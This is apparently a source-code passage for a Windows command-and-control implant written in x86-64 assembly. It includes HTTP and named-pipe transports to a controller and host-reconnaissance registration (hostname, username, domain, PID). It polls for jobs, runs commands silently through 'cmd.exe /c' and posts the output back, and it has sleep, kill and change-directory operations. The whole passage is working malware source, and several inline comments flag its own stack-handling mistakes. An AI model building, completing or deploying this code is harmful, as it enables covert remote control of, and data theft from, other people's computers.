    lea rax, [rsp + 0x78]
    mov qword [rax], 0
    mov [rsp + 0x28], rax    ; index
    call [r13 + OFF_API_TABLE + API_WinHttpQueryHeaders]
    mov r15d, [rsp + 0x70]   ; status code

    ; Read response body (use non-volatile r14/r15 to survive API calls)
    lea r14, [r13 + OFF_RESP]
    xor r15d, r15d            ; total bytes read
.hr_read_loop:
    mov dword [rsp + 0x60], 0
    mov rcx, rbx
    lea rdx, [rsp + 0x60]    ; lpdwNumberOfBytesAvailable
    call [r13 + OFF_API_TABLE + API_WinHttpQueryDataAvailable]
    test eax, eax
    jz .hr_read_done
    mov eax, [rsp + 0x60]
    test eax, eax
    jz .hr_read_done
    ; Don't overflow resp buffer (64KB)
    mov ecx, 65530
    sub ecx, r15d
    cmp eax, ecx
    jle .hr_read_ok
    mov eax, ecx
.hr_read_ok:
    test eax, eax
    jle .hr_read_done
    mov rcx, rbx
    lea rdx, [r14 + r15]     ; buffer
    mov r8d, eax              ; bytes to read
    lea r9, [rsp + 0x60]      ; bytes read
    call [r13 + OFF_API_TABLE + API_WinHttpReadData]
    test eax, eax
    jz .hr_read_done
    add r15d, [rsp + 0x60]
    jmp .hr_read_loop

.hr_read_done:
    mov byte [r14 + r15], 0   ; null terminate
    ; Close request handle
    mov rcx, rbx
    call [r13 + OFF_API_TABLE + API_WinHttpCloseHandle]
    mov eax, r15d             ; return body length
    jmp .hr_done

.hr_close_fail:
    mov rcx, rbx
    call [r13 + OFF_API_TABLE + API_WinHttpCloseHandle]
.hr_fail:
    mov eax, -1
.hr_done:
    ; Store status code in r15d for caller to retrieve if needed
    ; We'll just use a global approach: caller checks OFF_RESP
    add rsp, 0x108
    pop r15
    pop r14
    pop r12
    pop rdi
    pop rsi
    pop rbx
    ret

.s_content_type: db 'Content-Type: application/json', 0

; http_post: POST to path with body
; Input: rcx = path (ASCII), rdx = body (ASCII)
; Output: eax = response length, -1 on error
;         response in [r13 + OFF_RESP]
http_post:
    push rbx
    sub rsp, 0x60           ; 0x20 wide buf + 0x40 working space
    mov [rsp + 0x50], rcx    ; path
    mov [rsp + 0x58], rdx    ; body
    ; Get body length
    mov rcx, rdx
    call str_len
    mov [rsp + 0x48], eax    ; save body_len

    ; Convert "POST" to wide at [rsp]
    lea rsi, [.s_POST]
    lea rdi, [rsp]
.hp_w:
    movzx eax, byte [rsi]
    mov [rdi], ax
    add rdi, 2
    inc rsi
    test al, al
    jnz .hp_w

    ; Call http_request(method_wide, path, body, body_len)
    lea rcx, [rsp]            ; method wide (on stack, stays valid)
    mov rdx, [rsp + 0x50]     ; path
    mov r8, [rsp + 0x58]      ; body
    mov r9d, [rsp + 0x48]     ; body_len
    call http_request
    add rsp, 0x60
    pop rbx
    ret
.s_POST: db 'POST', 0

; http_get: GET path
; Input: rcx = path (ASCII)
; Output: eax = response length, -1 on error
http_get:
    push rbx
    sub rsp, 0x60
    mov [rsp + 0x50], rcx    ; path

    ; Convert "GET" to wide at [rsp]
    lea rsi, [.s_GET]
    lea rdi, [rsp]
.hg_w:
    movzx eax, byte [rsi]
    mov [rdi], ax
    add rdi, 2
    inc rsi
    test al, al
    jnz .hg_w

    lea rcx, [rsp]            ; method wide
    mov rdx, [rsp + 0x50]     ; path
    xor r8, r8                ; no body
    xor r9d, r9d
    call http_request
    add rsp, 0x60
    pop rbx
    ret
.s_GET: db 'GET', 0

; ============================================================================
; SMB TRANSPORT (Named Pipes)
; ============================================================================

smb_connect:
    sub rsp, 0x38

    ; Close existing handle if any
    mov rcx, [r13 + OFF_PIPE_HANDLE]
    test rcx, rcx
    jz .smbc_open
    cmp rcx, -1
    je .smbc_open
    call [r13 + OFF_API_TABLE + API_CloseHandle]

.smbc_open:
    ; CreateFileA(pipe_path, GENERIC_READ|GENERIC_WRITE, 0, NULL, OPEN_EXISTING, 0, NULL)
    lea rcx, [r12 + config.url - config]
    mov edx, GENERIC_READ | GENERIC_WRITE
    xor r8d, r8d
    xor r9, r9
    mov qword [rsp + 0x20], OPEN_EXISTING
    mov qword [rsp + 0x28], 0
    mov qword [rsp + 0x30], 0
    ; We need CreateFileA — resolve it
    ; Actually, it's in kernel32. Let me add it to the API table.
    ; For now, use LoadLibraryA + GetProcAddress
    mov rcx, r14             ; kernel32 base
    mov edx, H_CreateFileA
    call resolve_export
    test rax, rax
    jz .smbc_fail

    ; Call CreateFileA
    lea rcx, [r12 + config.url - config]
    mov edx, GENERIC_READ | GENERIC_WRITE
    xor r8d, r8d
    xor r9, r9
    push 0                    ; hTemplateFile
    push 0                    ; dwFlagsAndAttributes
    push OPEN_EXISTING        ; dwCreationDisposition
    sub rsp, 0x20             ; shadow space
    call rax
    add rsp, 0x38
    cmp rax, -1
    je .smbc_fail
    mov [r13 + OFF_PIPE_HANDLE], rax
    mov eax, 1
    jmp .smbc_done

.smbc_fail:
    mov qword [r13 + OFF_PIPE_HANDLE], -1
    xor eax, eax
.smbc_done:
    add rsp, 0x38
    ret

; smb_send_recv: Send JSON, receive JSON over named pipe
; Input:  rcx = json body (ASCII)
; Output: eax = response length, -1 on error
;         response in [r13 + OFF_RESP]
smb_send_recv:
    push rbx
    push rsi
    sub rsp, 0x48

    mov rsi, rcx
    call str_len
    mov ebx, eax             ; body length

    ; Write 4-byte big-endian length
    lea rcx, [rsp + 0x20]
    mov eax, ebx
    bswap eax
    mov [rcx], eax

    ; WriteFile(pipe, lenbuf, 4, &written, NULL)
    mov rcx, [r13 + OFF_PIPE_HANDLE]
    lea rdx, [rsp + 0x20]
    mov r8d, 4
    lea r9, [rsp + 0x28]
    mov qword [rsp + 0x20], 0 ; WRONG overlapping - use different offset
    ; Fix: use stack properly
    sub rsp, 0x10
    lea rcx, [rsp + 0x10]   ; temp for length bytes
    mov eax, ebx
    bswap eax
    mov [rcx], eax
    mov rcx, [r13 + OFF_PIPE_HANDLE]
    lea rdx, [rsp + 0x10]
    mov r8d, 4
    lea r9, [rsp + 0x08]     ; &written
    mov qword [rsp + 0x20], 0
    call [r13 + OFF_API_TABLE + API_WriteFile]
    add rsp, 0x10
    test eax, eax
    jz .ssr_fail

    ; WriteFile(pipe, body, len, &written, NULL)
    mov rcx, [r13 + OFF_PIPE_HANDLE]
    mov rdx, rsi
    mov r8d, ebx
    lea r9, [rsp + 0x28]
    mov qword [rsp + 0x20], 0
    call [r13 + OFF_API_TABLE + API_WriteFile]
    test eax, eax
    jz .ssr_fail

    ; Read 4-byte length prefix
    mov rcx, [r13 + OFF_PIPE_HANDLE]
    lea rdx, [rsp + 0x20]
    mov r8d, 4
    lea r9, [rsp + 0x28]
    mov qword [rsp + 0x20], 0
    call [r13 + OFF_API_TABLE + API_ReadFile]
    test eax, eax
    jz .ssr_fail

    mov eax, [rsp + 0x20]
    bswap eax                 ; big-endian to host
    mov ebx, eax              ; response length
    cmp ebx, 65530
    jg .ssr_fail

    ; Read response body
    lea rdi, [r13 + OFF_RESP]
    xor esi, esi
.ssr_read:
    cmp esi, ebx
    jge .ssr_read_done
    mov rcx, [r13 + OFF_PIPE_HANDLE]
    lea rdx, [rdi + rsi]
    mov r8d, ebx
    sub r8d, esi
    lea r9, [rsp + 0x28]
    mov qword [rsp + 0x20], 0
    call [r13 + OFF_API_TABLE + API_ReadFile]
    test eax, eax
    jz .ssr_fail
    add esi, [rsp + 0x28]
    jmp .ssr_read

.ssr_read_done:
    mov byte [rdi + rsi], 0
    mov eax, esi
    jmp .ssr_done

.ssr_fail:
    mov eax, -1
.ssr_done:
    add rsp, 0x48
    pop rsi
    pop rbx
    ret

; ============================================================================
; TRANSPORT DISPATCH
; ============================================================================

transport_init:
    cmp dword [r12 + config.transport - config], TRANSPORT_SMB
    je smb_connect
    jmp http_init

; transport_post: POST path with body
; Input:  rcx = path (ASCII), rdx = body (ASCII)
; Output: eax = response length or -1
transport_post:
    cmp dword [r12 + config.transport - config], TRANSPORT_SMB
    je .tp_smb
    ; HTTP
    jmp http_post

.tp_smb:
    ; For SMB, inject "action":"path" into the body
    push rbx
    push rsi
    push rdi
    sub rsp, 0x40

    mov rsi, rcx             ; path
    mov rdi, rdx             ; body

    ; Extract action from path (skip leading /)
    mov rcx, rsi
    cmp byte [rcx], '/'
    jne .tp_smb_act
    inc rcx
.tp_smb_act:
    ; Build: {"action":"xxx", ... rest of body minus opening brace }
    lea rbx, [r13 + OFF_BODY]
    ; {"action":"
    mov rcx, rbx
    lea rdx, [.s_action_prefix]
    call str_cpy

    ; Append action (path component)
    mov rcx, rbx
    mov rdx, rsi
    cmp byte [rdx], '/'
    jne .tp_smb_cat
    inc rdx
.tp_smb_cat:
    call str_cat

    ; Append ","
    mov rcx, rbx
    lea rdx, [.s_action_mid]
    call str_cat

    ; Append rest of body (skip opening brace)
    cmp byte [rdi], '{'
    jne .tp_smb_nobody
    inc rdi
.tp_smb_nobody:
    mov rcx, rbx
    mov rdx, rdi
    call str_cat

    ; Send via pipe
    mov rcx, rbx
    call smb_send_recv

    add rsp, 0x40
    pop rdi
    pop rsi
    pop rbx
    ret

.s_action_prefix: db '{"action":"', 0
.s_action_mid:    db '",', 0

; transport_get: GET path
; Input:  rcx = path (ASCII)
; Output: eax = response length or -1
transport_get:
    cmp dword [r12 + config.transport - config], TRANSPORT_SMB
    je .tg_smb
    jmp http_get

.tg_smb:
    ; For SMB: build {"action":"inwards","id":"agent_id"}
    push rbx
    push rsi
    sub rsp, 0x38

    mov rsi, rcx

    lea rbx, [r13 + OFF_BODY]
    mov rcx, rbx
    lea rdx, [.s_tg_action_prefix]
    call str_cpy

    ; Extract action from path
    mov rcx, rsi
    cmp byte [rcx], '/'
    jne .tg_act
    inc rcx
.tg_act:
    ; Find end of action (before ? or end)
    mov rdx, rcx
    push rdx
    xor eax, eax
.tg_act_len:
    movzx edx, byte [rcx + rax]
    test dl, dl
    jz .tg_act_done
    cmp dl, '?'
    je .tg_act_done
    inc eax
    jmp .tg_act_len
.tg_act_done:
    ; Append action
    pop rdx
    mov rcx, rbx
    call str_cat
    ; Null-terminate after action (trim ? part)
    mov rcx, rbx
    call str_len
    ; Check if we need to find the action end
    ; Actually, str_cat will copy the whole thing including ?id=...
    ; Let me fix this - truncate at ?
    lea rcx, [r13 + OFF_BODY]
    call str_len
    lea rcx, [r13 + OFF_BODY]
.tg_find_q:
    cmp byte [rcx], 0
    je .tg_no_trim
    cmp byte [rcx], '?'
    je .tg_trim
    inc rcx
    jmp .tg_find_q
.tg_trim:
    mov byte [rcx], 0        ; cut at ?
.tg_no_trim:

    ; Append ","id":"agent_id"}
    mov rcx, rbx
    lea rdx, [.s_id_prefix]
    call str_cat
    mov rcx, rbx
    lea rdx, [r13 + OFF_AGENT_ID]
    call str_cat
    mov rcx, rbx
    lea rdx, [.s_id_suffix]
    call str_cat

    mov rcx, rbx
    call smb_send_recv

    add rsp, 0x38
    pop rsi
    pop rbx
    ret

.s_tg_action_prefix: db '{"action":"', 0
.s_id_prefix: db '","id":"', 0
.s_id_suffix: db '"}', 0

; ============================================================================
; COMMAND EXECUTION
; Input: rcx = command string
; Output: eax = exit code (0 = success)
;         output in [r13 + OFF_CMD_OUT]
; ============================================================================
exec_cmd:
    push rbx
    push rsi
    push rdi
    sub rsp, 0x120

    mov rsi, rcx

    ; Create pipe for stdout capture
    lea rcx, [rsp + 0x80]    ; hRead
    lea rdx, [rsp + 0x88]    ; hWrite
    lea r8, [rsp + 0x90]     ; SECURITY_ATTRIBUTES
    mov dword [r8], 24       ; nLength
    mov qword [r8 + 8], 0    ; lpSecurityDescriptor
    mov dword [r8 + 16], 1   ; bInheritHandle = TRUE
    xor r9d, r9d
    call [r13 + OFF_API_TABLE + API_CreatePipe]
    test eax, eax
    jz .ec_fail

    ; SetHandleInformation(hRead, HANDLE_FLAG_INHERIT, 0)
    mov rcx, [rsp + 0x80]
    mov edx, HANDLE_FLAG_INHERIT
    xor r8d, r8d
    call [r13 + OFF_API_TABLE + API_SetHandleInformation]

    ; Build command line: "cmd.exe /c <command>"
    lea rdi, [rsp + 0xA0]
    lea rcx, [rdi]
    lea rdx, [.s_cmdexe]
    call str_cpy
    mov rcx, rdi
    mov rdx, rsi
    call str_cat

    ; STARTUPINFOA (104 bytes on x64)
    lea rbx, [r13 + OFF_CMD_OUT]
    ; Use BSS area temporarily for STARTUPINFO + PROCESS_INFORMATION
    ; STARTUPINFO at [rsp - big enough] - let's use stack
    ; Actually, we need quite a bit of stack for these structs
    sub rsp, 0x100           ; STARTUPINFOA (104) + PROCESS_INFORMATION (24) + padding
    lea rcx, [rsp]           ; zero out
    mov rdi, rcx
    mov ecx, 0x100
    xor al, al
    rep stosb

    lea rdi, [rsp]           ; STARTUPINFOA
    mov dword [rdi], 104     ; cb
    mov dword [rdi + 60], STARTF_USESTDHANDLES ; dwFlags
    mov rax, [rsp + 0x100 + 0x88]  ; hWrite
    mov [rdi + 80], rax      ; hStdOutput
    mov [rdi + 88], rax      ; hStdError
    ; hStdInput - leave as 0

    ; CreateProcessA
    xor rcx, rcx             ; lpApplicationName
    lea rdx, [rsp + 0x100 + 0xA0]  ; lpCommandLine
    xor r8, r8               ; lpProcessAttributes
    xor r9, r9               ; lpThreadAttributes
    mov dword [rsp + 0x20], 1 ; bInheritHandles = TRUE
    mov dword [rsp + 0x28], CREATE_NO_WINDOW
    mov qword [rsp + 0x30], 0 ; lpEnvironment
    mov qword [rsp + 0x38], 0 ; lpCurrentDirectory
    lea rax, [rdi]            ; lpStartupInfo
    mov [rsp + 0x40], rax
    lea rax, [rdi + 104]      ; lpProcessInformation
    mov [rsp + 0x48], rax
    call [r13 + OFF_API_TABLE + API_CreateProcessA]

    ; Close write end of pipe
    push rax
    mov rcx, [rsp + 0x108 + 0x88]  ; hWrite
    call [r13 + OFF_API_TABLE + API_CloseHandle]
    pop rax

    test eax, eax
    jz .ec_fail2

    ; Read stdout
    lea rbx, [r13 + OFF_CMD_OUT]
    xor esi, esi             ; total read
.ec_read:
    cmp esi, 32760
    jge .ec_read_done
    mov rcx, [rsp + 0x100 + 0x80]  ; hRead
    lea rdx, [rbx + rsi]
    mov r8d, 32760
    sub r8d, esi
    lea r9, [rsp + 0x10]     ; bytes read
    mov qword [rsp + 0x20], 0
    call [r13 + OFF_API_TABLE + API_ReadFile]
    test eax, eax
    jz .ec_read_done
    mov eax, [rsp + 0x10]
    test eax, eax
    jz .ec_read_done
    add esi, eax
    jmp .ec_read
.ec_read_done:
    mov byte [rbx + rsi], 0

    ; Close read pipe
    mov rcx, [rsp + 0x100 + 0x80]
    call [r13 + OFF_API_TABLE + API_CloseHandle]

    ; Wait for process
    lea rdi, [rsp]
    mov rcx, [rdi + 104]     ; hProcess (from PROCESS_INFORMATION)
    mov edx, 30000           ; 30 second timeout
    call [r13 + OFF_API_TABLE + API_WaitForSingleObject]

    ; Get exit code
    lea rdi, [rsp]
    mov rcx, [rdi + 104]
    lea rdx, [rsp + 0x10]
    call [r13 + OFF_API_TABLE + API_GetExitCodeProcess]
    mov eax, [rsp + 0x10]    ; exit code

    ; Close handles
    push rax
    lea rdi, [rsp + 8]
    mov rcx, [rdi + 104]     ; hProcess
    call [r13 + OFF_API_TABLE + API_CloseHandle]
    lea rdi, [rsp + 8]
    mov rcx, [rdi + 112]     ; hThread
    call [r13 + OFF_API_TABLE + API_CloseHandle]
    pop rax

    add rsp, 0x100
    jmp .ec_done

.ec_fail2:
    mov rcx, [rsp + 0x100 + 0x80]
    call [r13 + OFF_API_TABLE + API_CloseHandle]
    add rsp, 0x100
.ec_fail:
    lea rbx, [r13 + OFF_CMD_OUT]
    lea rcx, [rbx]
    lea rdx, [.s_create_fail]
    call str_cpy
    mov eax, 1               ; failure
.ec_done:
    add rsp, 0x120
    pop rdi
    pop rsi
    pop rbx
    ret

.s_cmdexe:      db 'cmd.exe /c ', 0
.s_create_fail: db 'CreateProcess failed', 0

; ============================================================================
; AGENT PROTOCOL FUNCTIONS
; ============================================================================

; Build and send registration JSON
agent_register:
    push rbx                ; save rbx (non-volatile, safe across calls)
    sub rsp, 0x40

    mov byte [r12 + 15], 25      ; stage 25: in agent_register
    lea rbx, [r13 + OFF_BODY]  ; rbx = body ptr (non-volatile, survives calls)
    mov rcx, rbx
    lea rdx, [.s_reg1]
    call str_cpy
    mov byte [r12 + 15], 26      ; stage 26: first str_cpy done
    mov rcx, rbx
    lea rdx, [r13 + OFF_HOSTNAME]
    call str_cat
    mov rcx, rbx
    lea rdx, [.s_reg2]
    call str_cat
    mov rcx, rbx
    lea rdx, [r13 + OFF_USERNAME]
    call str_cat
    mov rcx, rbx
    lea rdx, [.s_reg3]
    call str_cat
    mov rcx, rbx
    lea rdx, [r13 + OFF_DOMAIN]
    call str_cat
    mov rcx, rbx
    lea rdx, [.s_reg4]
    call str_cat
    mov rcx, rbx
    lea rdx, [r13 + OFF_PID_STR]
    call str_cat
    mov rcx, rbx
    lea rdx, [.s_reg5]
    call str_cat

    mov byte [r12 + 15], 30      ; stage 30: JSON built, posting
    ; POST /register
    lea rcx, [.s_register_path]
    mov rdx, rbx
    call transport_post
    mov byte [r12 + 15], 31      ; stage 31: POST returned
    cmp eax, 0
    jle .ar_fail

    ; Debug: store first 3 bytes of response at config offsets 12-14
    movzx eax, byte [r13 + OFF_RESP]
    mov [r12 + 14], al
    movzx eax, byte [r13 + OFF_RESP + 1]
    mov [r12 + 13], al
    movzx eax, byte [r13 + OFF_RESP + 2]
    mov [r12 + 12], al
    ; Extract "id" from response
    lea rcx, [r13 + OFF_RESP]
    lea rdx, [.s_key_id]
    lea r8, [r13 + OFF_AGENT_ID]
    mov r9d, 64
    call json_extract_to_buf
    test eax, eax
    jz .ar_fail

    mov byte [r12 + 15], 33      ; stage 33: registered!
    mov eax, 1
    jmp .ar_done
.ar_fail:
    mov byte [r12 + 15], 39      ; stage 39: register failed
    xor eax, eax
.ar_done:
    add rsp, 0x40
    pop rbx
    ret

.s_register_path: db '/register', 0
.s_key_id:        db 'id', 0
.s_reg1: db '{"hostname":"', 0
.s_reg2: db '","username":"', 0
.s_reg3: db '","domain":"', 0
.s_reg4: db '","pid":', 0
.s_reg5: db ',"arch":"x64","os":"windows","proc":"native","sleep":2}', 0

; Agent checkin
agent_checkin:
    push rbx
    sub rsp, 0x40

    ; Get CWD
    lea rcx, [r13 + OFF_CWD]
    mov edx, 512
    call [r13 + OFF_API_TABLE + API_GetCurrentDirectoryA]

    ; Escape CWD
    lea rsi, [r13 + OFF_CWD]
    lea rdi, [r13 + OFF_ESCAPED]
    mov ecx, 16000
    call json_escape

    ; Build checkin body
    lea rbx, [r13 + OFF_BODY]
    mov rcx, rbx
    lea rdx, [.s_ci1]
    call str_cpy
    mov rcx, rbx
    lea rdx, [r13 + OFF_AGENT_ID]
    call str_cat
    mov rcx, rbx
    lea rdx, [.s_ci2]
    call str_cat
    mov rcx, rbx
    lea rdx, [r13 + OFF_HOSTNAME]
    call str_cat
    mov rcx, rbx
    lea rdx, [.s_ci3]
    call str_cat
    mov rcx, rbx
    lea rdx, [r13 + OFF_USERNAME]
    call str_cat
    mov rcx, rbx
    lea rdx, [.s_ci4]
    call str_cat
    mov rcx, rbx
    lea rdx, [r13 + OFF_DOMAIN]
    call str_cat
    mov rcx, rbx
    lea rdx, [.s_ci5]
    call str_cat
    mov rcx, rbx
    lea rdx, [r13 + OFF_PID_STR]
    call str_cat
    mov rcx, rbx
    lea rdx, [.s_ci6]
    call str_cat
    mov rcx, rbx
    lea rdx, [r13 + OFF_ESCAPED]  ; escaped CWD
    call str_cat
    mov rcx, rbx
    lea rdx, [.s_ci7]
    call str_cat

    lea rcx, [.s_checkin_path]
    mov rdx, rbx
    call transport_post

    ; Check for re-register
    lea rcx, [r13 + OFF_RESP]
    lea rdx, [.s_reregister]
    call str_str
    test rax, rax
    jz .ac_done
    ; Clear agent ID
    mov byte [r13 + OFF_AGENT_ID], 0
.ac_done:
    add rsp, 0x40
    pop rbx
    ret

.s_checkin_path: db '/checkin', 0
.s_reregister:   db 're-register', 0
.s_ci1: db '{"id":"', 0
.s_ci2: db '","hostname":"', 0
.s_ci3: db '","username":"', 0
.s_ci4: db '","domain":"', 0
.s_ci5: db '","pid":', 0
.s_ci6: db ',"cwd":"', 0
.s_ci7: db '","arch":"x64","os":"windows","proc":"native","sleep":2}', 0

; Agent poll for work
; Output: eax = 1 (got job), 0 (no work), -1 (error)
;         Job data in OFF_RESP
agent_poll:
    sub rsp, 0x38

    ; Build path: /inwards?id=<agent_id>
    lea rdi, [r13 + OFF_CWD]      ; reuse CWD buffer for path
    mov rcx, rdi
    lea rdx, [.s_inwards]
    call str_cpy
    mov rcx, rdi
    lea rdx, [r13 + OFF_AGENT_ID]
    call str_cat

    mov rcx, rdi
    call transport_get

    cmp eax, -1
    je .ap_err
    cmp eax, 0
    jle .ap_nowork

    ; Check for re-register
    lea rcx, [r13 + OFF_RESP]
    lea rdx, [.s_reregister2]
    call str_str
    test rax, rax
    jnz .ap_rereg

    ; Check for no_work (SMB)
    lea rcx, [r13 + OFF_RESP]
    lea rdx, [.s_no_work]
    call str_str
    test rax, rax
    jnz .ap_nowork

    ; Check if we got a job (has "op" field)
    lea rcx, [r13 + OFF_RESP]
    lea rdx, [.s_key_op]
    call str_str
    test rax, rax
    jz .ap_nowork

    mov eax, 1
    jmp .ap_done
.ap_rereg:
    mov byte [r13 + OFF_AGENT_ID], 0
.ap_nowork:
    xor eax, eax
    jmp .ap_done
.ap_err:
    mov eax, -1
.ap_done:
    add rsp, 0x38
    ret

.s_inwards:     db '/inwards?id=', 0
.s_reregister2: db 're-register', 0
.s_no_work:     db 'no_work', 0
.s_key_op:      db '"op"', 0

; Process a received job
agent_process_job:
    push rbx
    push rsi
    sub rsp, 0x58

    ; Extract job ID and op from OFF_RESP
    ; Job ID
    lea rcx, [r13 + OFF_RESP]
    lea rdx, [.s_key_id2]
    lea r8, [rsp + 0x30]     ; temp for job ID (on stack)
    mov r9d, 64
    call json_extract_to_buf
    test eax, eax
    jz .apj_done

    ; Op
    lea rcx, [r13 + OFF_RESP]
    lea rdx, [.s_key_op2]
    call json_get_str         ; rax = op start, ecx = op length
    test rax, rax
    jz .apj_done

    ; Copy op to CMD_OUT buffer temporarily
    mov rsi, rax
    mov ebx, ecx
    lea rdi, [r13 + OFF_CMD_OUT]
    push rdi
    mov rcx, rdi
    mov rdx, rsi
    ; Copy ecx bytes
    push rcx
    mov rcx, rdi
    mov edx, ebx
.apj_copy_op:
    test edx, edx
    jz .apj_op_null
    mov al, [rsi]
    mov [rcx], al
    inc rsi
    inc rcx
    dec edx
    jmp .apj_copy_op
.apj_op_null:
    mov byte [rcx], 0
    pop rcx
    pop rdi

    ; Now rdi = op string, [rsp + 0x30] = job ID

    ; --- Check built-in ops ---

    ; __sleep__
    lea rcx, [rdi]
    lea rdx, [.s_sleep]
    call str_str
    test rax, rax
    jz .apj_not_sleep
    ; Parse number after "__sleep__ "
    lea rcx, [rdi + 10]
    ; Simple atoi
    xor eax, eax
.apj_sleep_atoi:
    movzx edx, byte [rcx]
    sub dl, '0'
    cmp dl, 9
    ja .apj_sleep_set
    imul eax, eax, 10
    add eax, edx
    inc rcx
    jmp .apj_sleep_atoi
.apj_sleep_set:
    test eax, eax
    jz .apj_done
    imul eax, eax, 1000
    mov [r12 + config.sleep_ms - config], eax
    ; Post result
    lea rcx, [rsp + 0x30]    ; job ID
    mov edx, 1               ; ok
    lea r8, [.s_sleep_ok]
    call agent_post_result_simple
    jmp .apj_done

.apj_not_sleep:
    ; __kill__
    lea rcx, [rdi]
    lea rdx, [.s_kill]
    call str_str
    test rax, rax
    jz .apj_not_kill
    lea rcx, [rsp + 0x30]
    mov edx, 1
    lea r8, [.s_kill_msg]
    call agent_post_result_simple
    ; Exit
    xor ecx, ecx
    call [r13 + OFF_API_TABLE + API_ExitProcess]

.apj_not_kill:
    ; __cd__
    lea rcx, [rdi]
    lea rdx, [.s_cd]
    call str_str
    test rax, rax
    jz .apj_not_cd
    lea rcx, [rdi + 6]       ; path after "__cd__ "
    call [r13 + OFF_API_TABLE + API_SetCurrentDirectoryA]
    test eax, eax
    jz .apj_cd_fail
    ; Get new CWD
    lea rcx, [r13 + OFF_CMD_OUT]
    mov edx, 512
    call [r13 + OFF_API_TABLE + API_GetCurrentDirectoryA]
    lea rcx, [rsp + 0x30]
    mov edx, 1
    lea r8, [r13 + OFF_CMD_OUT]
    call agent_post_result_simple
    jmp .apj_done
.apj_cd_fail:
    lea rcx, [rsp + 0x30]
    mov edx, 0
    lea r8, [.s_cd_fail]
    call agent_post_result_simple
    jmp .apj_done

.apj_not_cd:
    ; __upload__ (file exfil - TODO: implement in assembly, complex)
    ; For now, fall through to command execution

    ; --- Default: execute command ---
    mov rcx, rbx
    call exec_cmd
    mov ebx, eax              ; save exit code

    ; Post result
    ; Escape output
    lea rsi, [r13 + OFF_CMD_OUT]
    lea rdi, [r13 + OFF_ESCAPED]
    mov ecx, 16000
    call json_escape

    ; Build outwards body
    lea rbx, [r13 + OFF_BODY]
    mov rcx, rbx
    lea rdx, [.s_out1]
    call str_cpy
    mov rcx, rbx
    lea rdx, [rsp + 0x30]    ; job ID
    call str_cat
    mov rcx, rbx
    test ebx, ebx
    jnz .apj_ok_false
    lea rdx, [.s_out_ok_true]
    jmp .apj_ok_set
.apj_ok_false:
    lea rdx, [.s_out_ok_true] ; exit code 0 = success in our convention...
    ; Actually: exec_cmd returns exitcode. 0 = success.
    ; But we stored exitcode in ebx. If ebx==0, ok=true.
    ; Wait, our convention: exec_cmd returns 0 for success? No, look at the C version:
    ; return (exitCode == 0) ? 1 : 0; — so 1 = success. Let me match that.
    ; ebx has the raw exit code from GetExitCodeProcess.
    ; We want ok = (ebx == 0)
.apj_ok_set:
    ; Re-evaluate: ebx = raw exit code
    cmp ebx, 0
    je .apj_was_ok
    lea rdx, [.s_out_ok_false]
    jmp .apj_ok_cat
.apj_was_ok:
    lea rdx, [.s_out_ok_true]
.apj_ok_cat:
    mov rcx, rbx
    call str_cat
    mov rcx, rbx
    lea rdx, [r13 + OFF_ESCAPED]
    call str_cat

    ; CWD
    lea rcx, [r13 + OFF_CWD]
    mov edx, 512
    call [r13 + OFF_API_TABLE + API_GetCurrentDirectoryA]
    lea rsi, [r13 + OFF_CWD]
    ; Escape CWD for the outwards JSON

    ; Escape CWD into a temporary spot at end of escaped buffer
    push rdi
    lea rsi, [r13 + OFF_CWD]
    lea rdi, [r13 + OFF_ESCAPED + 8192]
    mov ecx, 2048
    call json_escape
    pop rdi

    mov rcx, rbx
    lea rdx, [.s_out_cwd]
    call str_cat
    mov rcx, rbx
    lea rdx, [r13 + OFF_ESCAPED + 8192]
    call str_cat
    mov rcx, rbx
    lea rdx, [.s_out_end]
    call str_cat

    ; POST /outwards
    lea rcx, [.s_outwards_path]
    mov rdx, rbx
    call transport_post

.apj_done:
    add rsp, 0x58
    pop rsi
    pop rbx
    ret

.s_key_id2:     db 'id', 0
.s_key_op2:     db 'op', 0
.s_sleep:       db '__sleep__', 0
.s_sleep_ok:    db 'Sleep interval updated', 0
.s_kill:        db '__kill__', 0
.s_kill_msg:    db 'Agent terminated', 0
.s_cd:          db '__cd__', 0
.s_cd_fail:     db 'Failed to change directory', 0
.s_out1:        db '{"id":"', 0
.s_out_ok_true: db '","ok":true,"result":"', 0
.s_out_ok_false:db '","ok":false,"result":"', 0
.s_out_cwd:     db '","cwd":"', 0
.s_out_end:     db '"}', 0
.s_outwards_path: db '/outwards', 0

; Simple result poster for built-in ops
; Input: rcx = job ID, edx = ok (1/0), r8 = result string
agent_post_result_simple:
    push rbx
    push rsi
    push rdi
    push r15
    sub rsp, 0x38

    mov rsi, rcx             ; job ID
    mov ebx, edx             ; ok
    mov rdi, r8              ; result

    ; Escape result
    push rdi
    mov rsi, rdi
    lea rdi, [r13 + OFF_ESCAPED]
    mov ecx, 16000
    call json_escape
    pop rdi

    ; Get + escape CWD
    push rdi
    lea rcx, [r13 + OFF_CWD]
    mov edx, 512
    call [r13 + OFF_API_TABLE + API_GetCurrentDirectoryA]
    lea rsi, [r13 + OFF_CWD]
    lea rdi, [r13 + OFF_ESCAPED + 8192]
    mov ecx, 2048
    call json_escape
    pop rdi

    ; Build body
    lea r15, [r13 + OFF_BODY]
    mov rcx, r15
    lea rdx, [.s_apr1]
    call str_cpy
    mov rcx, r15
    mov rdx, rsi
    call str_cat
    test ebx, ebx
    jz .apr_false
    mov rcx, r15
    lea rdx, [.s_apr_true]
    call str_cat
    jmp .apr_result
.apr_false:
    mov rcx, r15
    lea rdx, [.s_apr_false]
    call str_cat
.apr_result:
    mov rcx, r15
    lea rdx, [r13 + OFF_ESCAPED]
    call str_cat
    mov rcx, r15
    lea rdx, [.s_apr_cwd]
    call str_cat
    mov rcx, r15
    lea rdx, [r13 + OFF_ESCAPED + 8192]
    call str_cat
    mov rcx, r15
    lea rdx, [.s_apr_end]
    call str_cat

    lea rcx, [.s_apr_path]
    mov rdx, r15
    call transport_post

    add rsp, 0x38
    pop r15
    pop rdi
    pop rsi
    pop rbx
    ret

.s_apr1:     db '{"id":"', 0
.s_apr_true: db '","ok":true,"result":"', 0
.s_apr_false:db '","ok":false,"result":"', 0
.s_apr_cwd:  db '","cwd":"', 0
.s_apr_end:  db '"}', 0
.s_apr_path: db '/outwards', 0
